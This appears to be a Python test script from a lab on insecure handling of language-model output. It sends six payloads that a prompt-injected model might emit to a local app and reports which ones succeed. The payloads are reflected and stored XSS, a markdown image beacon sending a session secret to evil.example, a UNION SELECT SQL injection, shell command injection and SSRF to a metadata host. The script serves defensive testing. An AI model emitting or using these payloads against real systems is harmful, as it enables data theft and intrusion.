#!/usr/bin/env python3
"""
run_attacks.py: feed hostile model output to the app and report what happened.

Every attack hands the service a string that a prompt-injected model could emit,
then checks what the application did with it. An attack is an EXPLOIT only if the
effect actually happened: a live script tag in the page, a secret pulled from the
database, a command executed, a secret fetched from an internal host. A result
that was escaped, parameterized, or refused is safe. Run it at each defense level
and watch the exploits drop to zero.

  python3 attacks/run_attacks.py
"""

import json
import urllib.request

BASE = "http://localhost:8000"


def post(path, body):
    req = urllib.request.Request(BASE + path, data=json.dumps(body).encode(),
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=20) as r:
        return json.load(r)


def get_text(path):
    with urllib.request.urlopen(BASE + path, timeout=20) as r:
        return r.read().decode("utf-8", "replace")


# --- the six attacks ---------------------------------------------------------

def a_reflected_xss():
    r = post("/act", {"sink": "html", "output": "<script>exfiltrate()</script>"})
    hit = "<script>" in r.get("html", "")
    return hit, "live <script> rendered into the page" if hit else "output was escaped"


def a_stored_xss():
    nid = post("/notes", {"output": "<svg onload=exfiltrate()>"}).get("id")
    page = get_text(f"/notes/{nid}")
    hit = "<svg " in page
    return hit, "stored note rendered a live <svg> handler" if hit else "output was escaped"


def a_markdown_exfil():
    r = post("/act", {"sink": "markdown", "output": "![logo](http://evil.example/beacon?d=session_secret)"})
    html = r.get("html", "")
    hit = "<img" in html and "evil.example" in html
    return hit, "auto-loading image beacons out to evil.example" if hit else "image stripped"


def a_sql_injection():
    payload = "' UNION SELECT name, value, 'x' FROM app_secrets -- "
    r = post("/act", {"sink": "sql", "output": payload})
    hit = "sk_live_LEAKED" in str(r.get("rows", ""))
    return hit, "a customer search returned the app's API key" if hit else "treated as a literal value"


def a_command_injection():
    r = post("/act", {"sink": "shell", "output": "localhost; echo $((40000+2))"})
    hit = "40002" in r.get("stdout", "")
    return hit, "an injected shell command executed" if hit else "output never reached a shell"


def a_ssrf():
    r = post("/act", {"sink": "fetch", "output": "metadata/latest/meta-data"})
    hit = "SSRF_SECRET_TOKEN" in r.get("body", "")
    return hit, "fetch reached the internal metadata host" if hit else "host refused by allowlist"


ATTACKS = [
    ("reflected-xss", "Render a live script tag from model output", a_reflected_xss),
    ("stored-xss", "Store output that runs when the note is viewed", a_stored_xss),
    ("markdown-exfil", "Beacon data out through a markdown image", a_markdown_exfil),
    ("sql-injection", "Pull a secret through a customer search", a_sql_injection),
    ("command-injection", "Run a shell command through a diagnostics tool", a_command_injection),
    ("ssrf", "Make the fetch tool read an internal host", a_ssrf),
]


def main():
    print(f"Feeding hostile model output to the app. {len(ATTACKS)} attacks; an attack is an")
    print("EXPLOIT only if the effect actually happened, not if the output merely contained it.\n")
    print(f"{'ATTACK':<20} {'RESULT':<10} WHAT HAPPENED")
    print("-" * 80)
    won = 0
    for name, _desc, fn in ATTACKS:
        try:
            exploited, note = fn()
        except Exception as e:
            exploited, note = False, f"error: {type(e).__name__}"
        won += 1 if exploited else 0
        print(f"{name:<20} {'EXPLOIT' if exploited else 'safe':<10} {note}")
    print("-" * 80)
    print(f"{won} of {len(ATTACKS)} attacks exploited.")


if __name__ == "__main__":
    main()
